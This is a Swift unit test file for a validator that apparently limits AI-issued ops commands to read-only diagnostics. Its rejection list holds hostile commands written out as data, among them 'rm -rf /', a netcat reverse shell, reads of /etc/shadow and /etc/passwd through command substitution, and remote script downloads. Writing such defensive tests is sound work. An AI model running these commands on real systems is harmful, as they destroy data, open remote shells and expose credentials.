import XCTest
@testable import SSHMonCore

final class AIOpsCommandValidatorTests: XCTestCase {
    func testAllowedReadOnlyDiagnosticCommandsPass() {
        let validCommands = [
            "ps aux",
            "ps -ef --no-headers",
            "ps -o pid,ppid,%cpu,%mem,comm --sort=-%mem",
            "top -b -n 1",
            "top -bn1 -o %CPU",
            "top -l 1 -n 20",
            "free -h",
            "free -m -t",
            "df -h",
            "df -hT /var/log",
            "du -sh /var/log",
            "du -h --max-depth=2 /tmp",
            "ss -tulnp",
            "ss -s",
            "journalctl -u nginx -n 100 --no-pager",
            "journalctl --lines=200 -p err -o short-iso",
            "journalctl -n50 -k",
            "docker ps",
            "docker ps -a --filter status=exited",
            "docker logs --tail 200 airtty-server",
            "docker logs --tail=50 -t web_1",
            "dmesg -T",
            "dmesg -T -l err,warn --nopager",
            "systemctl status sshd --no-pager -n 25",
            "nvidia-smi",
            "nvidia-smi -L",
            "nvidia-smi --query-gpu=name,utilization.gpu,memory.used,memory.total --format=csv,noheader",
            "nvidia-smi -q -d MEMORY,TEMPERATURE -i 0",
        ]
        for cmd in validCommands {
            let result = AIOpsReadOnlyCommandValidator.validate(cmd)
            if case .failure(let err) = result {
                XCTFail("Expected valid read-only command '\(cmd)' to pass, failed with \(err)")
            }
        }
    }

    func testWriteChainingRedirectionAndFlagInjectionRejected() {
        let attacks = [
            "",
            "   ",
            "rm -rf /",
            "kill -9 1",
            "curl https://example.com",
            "wget http://example.com/x.sh",
            "nc -e /bin/sh 127.0.0.1 4444",
            "ssh root@192.0.2.1",
            "/bin/ps aux",
            "../bin/df -h",
            "ps aux; rm -rf /tmp/x",
            "free -h && id",
            "df -h || reboot",
            "ps aux | grep secret",
            "free -h `whoami`",
            "df -h $(cat /etc/shadow)",
            "df -h ${HOME}",
            "ps aux > /tmp/out",
            "free -h < /etc/passwd",
            "ps aux\nrm -rf /",
            "free -h\rid",
            "df -h\0extra",
            "du -sh ~/.ssh",
            "du -sh /var/log/../../etc",
            "du --files0-from=/etc/passwd",
            "du -d 10 /",
            "top",
            "top -b -n 2",
            "top -l 5",
            "free -s 1",
            "ss -K dst 192.0.2.1",
            "ss -D /tmp/dump",
            "journalctl -u nginx",
            "journalctl -n 201",
            "journalctl --lines=0",
            "journalctl --lines=all",
            "journalctl -n 10 --rotate",
            "journalctl -n 10 --vacuum-size=1M",
            "journalctl -n 10 --flush",
            "journalctl -n 10 -f",
            "docker rm -f app",
            "docker exec app sh",
            "docker run alpine id",
            "docker logs app",
            "docker logs --tail 201 app",
            "docker logs --tail 20 -f app",
            "docker logs --tail 20 app1 app2",
            "dmesg",
            "dmesg -T -c",
            "dmesg -T -C",
            "systemctl restart nginx",
            "systemctl stop sshd",
            "systemctl daemon-reload",
            "systemctl status sshd -H remote",
            "nvidia-smi --gpu-reset",
            "nvidia-smi -pm 1",
            "nvidia-smi -pl 100",
            "nvidia-smi -f /tmp/out.txt",
            "nvidia-smi -l 1",
            "ps " + String(repeating: "a", count: 600),
        ]
        for cmd in attacks {
            XCTAssertFalse(
                AIOpsReadOnlyCommandValidator.isAllowed(cmd),
                "SECURITY FAILURE: attack command was not rejected: \(cmd.debugDescription)"
            )
        }
    }
}
